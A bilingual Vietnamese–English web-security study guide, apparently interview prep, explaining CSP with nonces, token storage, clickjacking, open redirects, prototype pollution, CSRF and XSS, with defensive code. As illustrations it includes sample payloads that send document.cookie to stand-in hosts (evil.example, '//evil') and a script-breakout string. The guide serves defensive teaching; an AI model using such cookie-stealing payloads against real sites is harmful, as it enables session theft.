1. **Inline scripts** (`<script>...</script>`, `onclick="..."` handlers, `javascript:` URLs): run only if the policy has `'unsafe-inline'`, or the script carries a matching `nonce`, or its content hash matches a `'sha256-...'` in the policy. Inline event handlers can't carry a nonce, so under a strict CSP they're always blocked.
2. **External scripts** (`<script src>`): the nonce is checked first. Without one, the URL is compared against the source list (`'self'`, domains).
3. **`'strict-dynamic'`**: when present, domain lists and `'self'` are **ignored**. Instead, an already-trusted script (via nonce/hash) may create new scripts with `document.createElement('script')`, and they inherit the trust. Parser-inserted scripts (e.g. via `document.write`) don't.
4. **`eval` and `new Function`**: blocked unless `'unsafe-eval'` is present.
5. On a violation: the script doesn't run, the browser fires a `securitypolicyviolation` event and sends a report if `report-to`/`report-uri` is set.

**Why are nonces better than domain allow-lists?** An allow-list like `script-src 'self' cdn.example.com` sounds strict, but if any URL on an allowed domain can return attacker-influenced JS (a JSONP endpoint, an old library on a public CDN with a template-execution gadget), the attacker just injects a perfectly valid `<script src="https://cdn.example.com/...">` and bypasses it. Nonces are different: the server generates a **fresh random value for every response**, an attacker injecting HTML can't guess it, so injected scripts always lack the right nonce. A nonce that stays fixed across responses loses all its value.

Other common directives: `object-src 'none'` (blocks plugins), `base-uri 'none'` (stops an attacker injecting `<base href>` to point every relative path at their server), `frame-ancestors` (who may embed the page in an iframe, anti-clickjacking, supersedes `X-Frame-Options`), `connect-src` (endpoints for `fetch`/WebSocket, limiting exfiltration paths).

Rolling it out on a live app: start with `Content-Security-Policy-Report-Only`. In this mode the browser goes through exactly the steps above but **only reports**, it doesn't block. You collect violations, move inline scripts and handlers into files or add nonces, and only then switch to the enforcing header. The diagram below is the browser's decision for one script.
:::

```mermaid
flowchart TD
    A["Browser is about to run a script"] --> B{"Nonce or hash matches policy?"}
    B -- "Yes" --> RUN["Run script"]
    B -- "No" --> C{"Inline script or handler?"}
    C -- "Yes" --> D{"unsafe-inline allowed?"}
    D -- "Yes" --> RUN
    D -- "No" --> BLOCK["Block and report violation"]
    C -- "No, external src" --> E{"strict-dynamic present?"}
    E -- "Yes" --> F{"Created by a trusted script via createElement?"}
    F -- "Yes" --> RUN
    F -- "No" --> BLOCK
    E -- "No" --> G{"URL matches source list?"}
    G -- "Yes" --> RUN
    G -- "No" --> BLOCK
```

```http
Content-Security-Policy:
  script-src 'nonce-r4nd0mPerRequest' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'self';
  report-to csp-endpoint
```

```html
<!-- Allowed: carries the per-response nonce -->
<script nonce="r4nd0mPerRequest" src="/static/app.js"></script>

<!-- Blocked: injected by an attacker, no nonce -->
<script>fetch('https://evil.example/steal?c=' + document.cookie)</script>

<!-- Blocked under strict CSP: inline handlers can't carry a nonce -->
<button onclick="doSomething()">Go</button>
```

:::vi
## 8. Lưu token ở đâu?

Câu hỏi "lưu token ở đâu" thực chất là chọn giữa hai rủi ro: bị XSS **đọc trộm** hay bị CSRF **mượn**.

| Nơi lưu / Storage | XSS đọc được? / Readable by XSS? | CSRF? | Ghi chú / Notes |
|---|---|---|---|
| `localStorage` | ✅ Yes | ❌ No | Một lỗi XSS là token bị gửi đi / one XSS and it's exfiltrated |
| Biến trong bộ nhớ / in-memory | ✅ Yes (while XSS runs) | ❌ No | Mất khi reload, kết hợp refresh token / lost on reload |
| Cookie `HttpOnly; Secure; SameSite` | ❌ No | ⚠️ Needs SameSite / CSRF token | Lựa chọn phổ biến / common choice |

Cơ chế của `HttpOnly`: trình duyệt vẫn lưu cookie và gửi kèm request như thường, nhưng **loại cookie đó khỏi** `document.cookie`. JS trên trang, kể cả script của kẻ tấn công, không có API nào để đọc giá trị. Token bị lấy cắp thì kẻ tấn công dùng được từ máy họ, kéo dài tới khi token hết hạn; token không lấy được thì cuộc tấn công chỉ tồn tại khi nạn nhân còn mở trang.

Nhưng phải nói rõ giới hạn: `HttpOnly` chỉ chống **đánh cắp**. Nếu XSS đang chạy, nó gọi `fetch('/api/transfer', { method: 'POST' })` **từ chính origin của bạn**: request là same-site, cookie được đính kèm, CSRF token (nếu đọc được từ trang) cũng lấy được. Vì vậy chống XSS luôn là ưu tiên số một; chọn nơi lưu token chỉ **giảm thiệt hại**. Một mô hình phổ biến: access token ngắn hạn giữ trong bộ nhớ, refresh token trong cookie `HttpOnly` với `Path` hẹp. Chi tiết luồng đăng nhập xem [đăng nhập end-to-end](#/fullstack/junior/auth-end-to-end) và [JWT, OAuth](#/backend/junior/jwt-oauth).
:::
:::en
## 8. Where to store tokens?

"Where do I store the token" is really a choice between two risks: XSS **stealing** it or CSRF **borrowing** it.

| Nơi lưu / Storage | XSS đọc được? / Readable by XSS? | CSRF? | Ghi chú / Notes |
|---|---|---|---|
| `localStorage` | ✅ Yes | ❌ No | Một lỗi XSS là token bị gửi đi / one XSS and it's exfiltrated |
| Biến trong bộ nhớ / in-memory | ✅ Yes (while XSS runs) | ❌ No | Mất khi reload, kết hợp refresh token / lost on reload |
| Cookie `HttpOnly; Secure; SameSite` | ❌ No | ⚠️ Needs SameSite / CSRF token | Lựa chọn phổ biến / common choice |

How `HttpOnly` works: the browser still stores the cookie and sends it with requests as usual, but **excludes it from** `document.cookie`. JS on the page, attacker script included, has no API to read its value. A stolen token can be used from the attacker's machine until it expires; a token that can't be stolen limits the attack to while the victim keeps the page open.

But be clear about the limit: `HttpOnly` only prevents **theft**. If XSS is running, it calls `fetch('/api/transfer', { method: 'POST' })` **from your own origin**: the request is same-site, the cookie is attached, and a CSRF token readable from the page can be grabbed too. So preventing XSS is always priority one; token storage only **limits the damage**. A common pattern: a short-lived access token in memory, a refresh token in an `HttpOnly` cookie with a narrow `Path`. For the full login flow see [end-to-end login](#/fullstack/junior/auth-end-to-end) and [JWT, OAuth](#/backend/junior/jwt-oauth).
:::

:::vi
## 9. Các lỗ hổng khác ở cấp Middle

- **Clickjacking**: trang của kẻ tấn công nhúng trang của bạn vào `<iframe>` với `opacity: 0`, đặt đúng nút "Xác nhận" dưới một nút mồi như "Nhận quà". Người dùng tưởng click trang kia nhưng thực ra click vào trang của bạn, với cookie của họ. Chống bằng `frame-ancestors 'none'`/`'self'` (hoặc `X-Frame-Options: DENY`): trình duyệt từ chối render trang trong iframe của origin không được phép.
- **Reverse tabnabbing**: trang mở bằng `target="_blank"` từng có quyền truy cập `window.opener` và đổi `opener.location` sang trang đăng nhập giả. Trình duyệt hiện đại mặc định `noopener` cho `target="_blank"`, nhưng thêm `rel="noopener noreferrer"` vẫn là thói quen tốt.
- **Open redirect**: `/login?next=https://evil.com`. Sau khi đăng nhập, người dùng bị đưa sang trang giả mạo với URL bắt đầu từ domain thật. Chỉ cho phép redirect tới path nội bộ; cẩn thận `//evil.com` (URL không có scheme vẫn là cross-origin).
- **postMessage**: mọi cửa sổ đều có thể gửi message cho cửa sổ của bạn. Luôn kiểm tra `event.origin`, và khi gửi thì chỉ định `targetOrigin` cụ thể thay vì `'*'`.
- **Supply chain**: một package npm bị chiếm chạy code với toàn quyền trên origin của bạn. Khóa phiên bản bằng lockfile, review dependency mới, dùng **Subresource Integrity** (`integrity="sha384-..."`): trình duyệt hash file tải về và từ chối chạy nếu không khớp.
- **Lộ secret trong bundle**: mọi thứ trong code frontend, kể cả biến môi trường build-time như `VITE_*`, `NEXT_PUBLIC_*`, đều **công khai**. Không đặt API secret ở đó.
- **Prototype pollution**: hàm deep-merge object từ input người dùng gặp key `__proto__` sẽ ghi vào `Object.prototype`, làm mọi object trong app có thêm thuộc tính đó. Kết hợp với code đọc config kiểu `options.html || default` có thể dẫn tới XSS. Chặn key `__proto__`, `constructor`, `prototype` hoặc dùng `Object.create(null)`/`Map`.
:::
:::en
## 9. Other vulnerabilities at Mid level

- **Clickjacking**: the attacker's page embeds yours in an `<iframe>` with `opacity: 0`, positioning your "Confirm" button right under a bait button like "Claim prize". The user thinks they're clicking the other page but actually clicks yours, with their cookies. Defend with `frame-ancestors 'none'`/`'self'` (or `X-Frame-Options: DENY`): the browser refuses to render the page inside an iframe from a disallowed origin.
- **Reverse tabnabbing**: a page opened with `target="_blank"` used to get `window.opener` and could change `opener.location` to a fake login page. Modern browsers default to `noopener` for `target="_blank"`, but adding `rel="noopener noreferrer"` is still a good habit.
- **Open redirect**: `/login?next=https://evil.com`. After logging in, the user is sent to a phishing page via a URL that started on the real domain. Only allow redirects to internal paths; watch out for `//evil.com` (a scheme-relative URL is still cross-origin).
- **postMessage**: any window can post a message to yours. Always check `event.origin`, and when sending, specify a concrete `targetOrigin` instead of `'*'`.
- **Supply chain**: a hijacked npm package runs with full power on your origin. Pin versions with a lockfile, review new dependencies, use **Subresource Integrity** (`integrity="sha384-..."`): the browser hashes the downloaded file and refuses to run it on mismatch.
- **Secrets in the bundle**: everything in frontend code, including build-time env vars like `VITE_*` and `NEXT_PUBLIC_*`, is **public**. Never put API secrets there.
- **Prototype pollution**: a deep-merge of user input that meets the key `__proto__` writes into `Object.prototype`, giving every object in the app that property. Combined with config reads like `options.html || default`, it can lead to XSS. Block the keys `__proto__`, `constructor`, `prototype`, or use `Object.create(null)`/`Map`.
:::

```ts
// ✅ Validate the sender of cross-window messages
window.addEventListener('message', (event) => {
  if (event.origin !== 'https://payments.example.com') return
  handlePaymentResult(event.data)
})

// ✅ Prevent open redirects: only same-origin paths, reject "//host"
function safeRedirect(next: string | null): string {
  if (!next || !next.startsWith('/') || next.startsWith('//') || next.startsWith('/\\')) return '/'
  return next
}

// ✅ Deep merge that refuses prototype keys
const BLOCKED = new Set(['__proto__', 'constructor', 'prototype'])
function safeMerge(target: Record<string, unknown>, source: Record<string, unknown>) {
  for (const key of Object.keys(source)) {
    if (BLOCKED.has(key)) continue
    const value = source[key]
    if (value && typeof value === 'object' && !Array.isArray(value)) {
      target[key] = safeMerge((target[key] as Record<string, unknown>) ?? {}, value as Record<string, unknown>)
    } else {
      target[key] = value
    }
  }
  return target
}
```

:::vi
## 10. Lỗi hay gặp

- **Nghĩ "dùng React là hết XSS"**, quên `dangerouslySetInnerHTML`, `href`, `ref.innerHTML`, thư viện markdown và state inline khi SSR.
- **Sanitize ở client trước khi gửi lên** rồi tin dữ liệu trong DB đã sạch. Kẻ tấn công gọi thẳng API, bỏ qua frontend. Sanitize khi **hiển thị**, hoặc ở server.
- **Tự viết regex lọc HTML**: trình duyệt parse khác regex, luôn có cách vượt qua.
- **Bật CSP với `'unsafe-inline'`** cho "chạy được" rồi coi như xong: script chèn inline vẫn chạy, CSP gần như vô dụng với XSS.
- **Dùng một nonce cố định** cho mọi response, hoặc cache nguyên trang HTML có nonce trên CDN (mọi người nhận cùng một nonce).
- **Dùng GET cho thao tác thay đổi dữ liệu**: `SameSite=Lax` cho phép GET top-level cross-site, nên một link là đủ để tấn công.
- **Ẩn nút "Xóa" trên giao diện và coi đó là phân quyền.** Phân quyền luôn kiểm tra ở server.
- **CORS phản chiếu mọi origin kèm `Allow-Credentials: true`**: tự tay mở lại đúng thứ SOP chặn (xem [CORS](#/fullstack/fresher/cors)).
:::
:::en
## 10. Common mistakes

- **Believing "we use React, so no XSS"**, forgetting `dangerouslySetInnerHTML`, `href`, `ref.innerHTML`, markdown libraries and inlined SSR state.
- **Sanitizing on the client before sending** and trusting the database is clean. Attackers call the API directly and skip your frontend. Sanitize on **output**, or on the server.
- **Writing your own regex HTML filter**: the browser parses differently from your regex; there's always a bypass.
- **Enabling CSP with `'unsafe-inline'`** "so it works" and calling it done: injected inline scripts still run, so CSP does almost nothing against XSS.
- **Reusing one fixed nonce** for every response, or caching a whole HTML page with a nonce on a CDN (everyone gets the same nonce).
- **Using GET for state-changing actions**: `SameSite=Lax` allows cross-site top-level GETs, so a single link is enough to attack.
- **Hiding the "Delete" button in the UI and calling it authorization.** Authorization is always checked on the server.
- **CORS that reflects any origin together with `Allow-Credentials: true`**: you re-open exactly what the SOP blocks (see [CORS](#/fullstack/fresher/cors)).
:::

:::vi
## 11. Câu hỏi phỏng vấn
:::
:::en
## 11. Interview questions
:::

<details>
<summary>Q1. XSS là gì, có mấy loại, React bảo vệ đến đâu? / What is XSS, what kinds exist, and how far does React protect you?</summary>

:::vi
XSS là khi dữ liệu không tin cậy được trình duyệt diễn giải thành code và chạy trên origin của trang, nên nó có toàn quyền như người dùng. Có ba loại: stored (payload lưu trong DB), reflected (payload trong URL, server in lại), DOM-based (JS phía client đưa dữ liệu từ source như `location.hash` vào sink như `innerHTML`). React an toàn với `{value}` vì nó gán text qua text node và thuộc tính qua `setAttribute`, HTML parser không bao giờ chạy trên giá trị đó. Nhưng React không hiểu ý nghĩa giá trị: `dangerouslySetInnerHTML`, `href` nhận `javascript:`, gán `innerHTML` qua ref, thư viện render HTML và JSON inline khi SSR vẫn là lỗ hổng. Cách chống: escape theo ngữ cảnh, sanitize bằng DOMPurify khi buộc phải render HTML, allow-list scheme URL, và CSP làm lớp thứ hai.
:::
:::en
XSS is when untrusted data gets interpreted by the browser as code and runs on the page's origin, so it has the user's full power. Three kinds: stored (payload saved in the DB), reflected (payload in the URL, echoed by the server), DOM-based (client JS moves data from a source like `location.hash` into a sink like `innerHTML`). React is safe for `{value}` because it sets text through text nodes and attributes through `setAttribute`; the HTML parser never runs on the value. But React doesn't understand what values mean: `dangerouslySetInnerHTML`, `href` with `javascript:`, `innerHTML` via a ref, HTML-rendering libraries and inlined SSR JSON are still holes. Defences: context-aware escaping, DOMPurify when you must render HTML, an allow-list of URL schemes, and CSP as a second layer.
:::

</details>

<details>
<summary>Q2. CSRF hoạt động thế nào và SameSite chặn nó ra sao? / How does CSRF work and how does SameSite stop it?</summary>

:::vi
CSRF lợi dụng việc trình duyệt tự đính kèm cookie vào request tới domain của cookie, bất kể trang nào khởi tạo. Trang độc hại submit một form POST tới `bank.com`, cookie session đi kèm, server tưởng người dùng tự làm. SOP không giúp được vì nó chỉ chặn đọc response, còn request đã được xử lý. `SameSite` thêm một bước kiểm tra trước khi đính kèm cookie: nếu site của trang khởi tạo khác site đích thì `Strict` không gửi cookie, `Lax` chỉ gửi khi là điều hướng top-level bằng GET. Giới hạn là "site" gồm cả subdomain, nên tôi vẫn thêm CSRF token hoặc kiểm tra header `Origin`, và tuyệt đối không dùng GET để ghi dữ liệu. Nếu xác thực bằng header `Authorization` thì không có CSRF, nhưng token lại đọc được bằng JS.
:::
:::en
CSRF exploits the browser automatically attaching cookies to requests for the cookie's domain, regardless of which page initiated them. A malicious page submits a POST form to `bank.com`, the session cookie rides along, and the server thinks the user did it. The SOP doesn't help because it only blocks reading the response; the request has already been processed. `SameSite` adds a check before attaching the cookie: if the initiating page's site differs from the target's, `Strict` sends no cookie and `Lax` only sends it on top-level GET navigations. The limit is that "site" includes subdomains, so I'd still add a CSRF token or check the `Origin` header, and never use GET for writes. If you authenticate with an `Authorization` header there's no CSRF, but then the token is readable by JS.
:::

</details>

<details>
<summary>Q3. Nên lưu access token ở localStorage hay cookie? / Should you store the access token in localStorage or a cookie?</summary>

:::vi
Không có đáp án tuyệt đối, đây là đánh đổi giữa bị XSS đọc trộm và bị CSRF mượn. `localStorage` không bị CSRF nhưng XSS đọc và gửi token đi, kẻ tấn công dùng được từ máy họ tới khi hết hạn. Cookie `HttpOnly; Secure; SameSite` bị loại khỏi `document.cookie` nên không bị đánh cắp, đổi lại phải xử lý CSRF. Tôi thường chọn cookie HttpOnly cho web app cùng site, hoặc access token ngắn hạn trong bộ nhớ cộng refresh token trong cookie HttpOnly. Nhưng tôi cũng nói rõ: nếu đã có XSS, kẻ tấn công vẫn gửi request từ chính trang mình và cookie vẫn đi kèm, nên ưu tiên thật sự là chống XSS.
:::
:::en
There's no absolute answer; it's a trade-off between XSS stealing the token and CSRF borrowing it. `localStorage` isn't exposed to CSRF, but XSS can read the token and send it away, and the attacker can use it from their own machine until it expires. An `HttpOnly; Secure; SameSite` cookie is excluded from `document.cookie`, so it can't be stolen, but you have to handle CSRF. I usually pick an HttpOnly cookie for same-site web apps, or a short-lived access token in memory plus a refresh token in an HttpOnly cookie. I'd also point out that once XSS exists, the attacker can still send requests from our own page with the cookie attached, so the real priority is preventing XSS.
:::

</details>

<details>
<summary>Q4. Bạn sẽ triển khai CSP cho một app đang chạy thế nào? / How would you roll out CSP on an existing app?</summary>

:::vi
Tôi bắt đầu với header `Content-Security-Policy-Report-Only` để trình duyệt chỉ báo cáo chứ không chặn, kèm endpoint nhận báo cáo. Tôi hướng tới strict CSP: `script-src` dùng nonce ngẫu nhiên sinh mới cho mỗi response cộng `'strict-dynamic'`, `object-src 'none'`, `base-uri 'none'`, `frame-ancestors` để chống clickjacking. Tôi tránh allow-list domain vì một endpoint JSONP hay thư viện cũ trên domain được phép là đủ để bypass. Sau đó tôi xem báo cáo, chuyển inline script sang file hoặc gắn nonce, bỏ inline event handler vì chúng không mang nonce được. Phải chú ý trang HTML có nonce không được cache chung trên CDN. Khi vi phạm hợp lệ về gần 0 thì chuyển sang enforce, vẫn giữ report để bắt regression.
:::
:::en
I'd start with `Content-Security-Policy-Report-Only` so the browser only reports instead of blocking, plus an endpoint to receive reports. I'd aim for a strict CSP: `script-src` with a fresh random nonce per response plus `'strict-dynamic'`, `object-src 'none'`, `base-uri 'none'`, and `frame-ancestors` against clickjacking. I'd avoid domain allow-lists, because one JSONP endpoint or old library on an allowed domain is enough to bypass them. Then I'd go through the reports, move inline scripts into files or add nonces, and remove inline event handlers since they can't carry a nonce. HTML pages carrying a nonce must not be shared-cached on a CDN. Once legitimate violations are near zero I'd switch to enforcing, keeping reporting on to catch regressions.
:::

</details>

<details>
<summary>Q5. Đoạn code này có lỗ hổng gì? / What's wrong with this code?</summary>

```tsx
function Profile({ user }: { user: { name: string; website: string } }) {
  return <a href={user.website}>{user.name}</a>
}
```

:::vi
`user.name` an toàn vì React gán nó như text node. Nhưng `user.website` do người dùng nhập; nếu là `javascript:fetch('//evil?c='+document.cookie)` thì React vẫn `setAttribute('href', ...)` hợp lệ, và click vào link sẽ chạy script trên origin của mình. Cần parse bằng `new URL` và chỉ cho phép `http:`/`https:`. Nếu mở tab mới thì thêm `rel="noopener noreferrer"`. Tốt nhất là validate ở server lúc lưu và kiểm tra lại lúc hiển thị.
:::
:::en
`user.name` is safe because React sets it as a text node. But `user.website` is user input; if it's `javascript:fetch('//evil?c='+document.cookie)`, React still does a valid `setAttribute('href', ...)`, and clicking the link runs the script on our origin. Parse it with `new URL` and allow only `http:`/`https:`. If it opens a new tab, add `rel="noopener noreferrer"`. Ideally validate on the server when saving and check again when rendering.
:::

</details>

<details>
<summary>Q6. Vì sao chèn JSON.stringify vào thẻ script khi SSR lại gây XSS? / Why can inlining JSON.stringify into a script tag during SSR cause XSS?</summary>

:::vi
Vì HTML tokenizer chạy trước JS parser. Trong thẻ `<script>`, tokenizer chỉ tìm chuỗi `</script>` để kết thúc thẻ, không hiểu chuỗi JS hay JSON. `JSON.stringify` không escape `<` hay `/`, nên nếu dữ liệu chứa `</script><img src=x onerror=...>`, thẻ script bị đóng giữa chừng và phần còn lại được parse như HTML, handler chạy. Cách sửa là escape `<` thành `\u003c` sau khi stringify (JSON vẫn cùng giá trị), hoặc dùng cơ chế serialize có sẵn của framework.
:::
:::en
Because the HTML tokenizer runs before the JS parser. Inside a `<script>` element the tokenizer only looks for `</script>` to end the element; it doesn't understand JS or JSON strings. `JSON.stringify` doesn't escape `<` or `/`, so if the data contains `</script><img src=x onerror=...>`, the script element closes early and the rest is parsed as HTML, so the handler runs. The fix is escaping `<` as `\u003c` after stringifying (the JSON keeps the same value), or using the framework's built-in serialization.
:::

</details>

:::vi
## 12. Tóm tắt

- Same-Origin Policy chặn **đọc** cross-origin, không chặn **gửi** hay **nhúng**; XSS, CSRF, clickjacking là các cách đi vòng qua nó.
- XSS: dữ liệu tới HTML parser hoặc JS engine như code. React an toàn với text và thuộc tính nhờ cơ chế DOM API, không an toàn với `dangerouslySetInnerHTML`, `href`, ref và JSON inline khi SSR.
- Buộc phải render HTML thì sanitize bằng thư viện dùng parser của trình duyệt (DOMPurify), ngay trước khi render; Trusted Types ép mọi sink qua policy.
- CSRF: cookie tự đi theo request. `SameSite` kiểm tra site trước khi đính kèm; bổ sung CSRF token, kiểm tra `Origin`, không ghi bằng GET.
- CSP với nonce mới mỗi response + `'strict-dynamic'` là lớp phòng thủ chiều sâu; triển khai qua Report-Only trước.
- `HttpOnly` chống đánh cắp token, không chống XSS gửi request thay người dùng. Mọi thứ trong bundle đều công khai, phân quyền ở server.
:::
:::en
## 12. Summary

- The Same-Origin Policy blocks cross-origin **reading**, not **sending** or **embedding**; XSS, CSRF and clickjacking are ways around it.
- XSS: data reaches the HTML parser or JS engine as code. React is safe for text and attributes thanks to DOM APIs, not for `dangerouslySetInnerHTML`, `href`, refs or inlined SSR JSON.
- When you must render HTML, sanitize with a library that uses the browser's parser (DOMPurify), right before rendering; Trusted Types force every sink through a policy.
- CSRF: cookies ride along automatically. `SameSite` checks the site before attaching; add CSRF tokens, `Origin` checks, and no writes over GET.
- CSP with a fresh per-response nonce + `'strict-dynamic'` is defence in depth; roll it out via Report-Only first.
- `HttpOnly` stops token theft, not XSS sending requests as the user. Everything in the bundle is public; authorization lives on the server.
:::
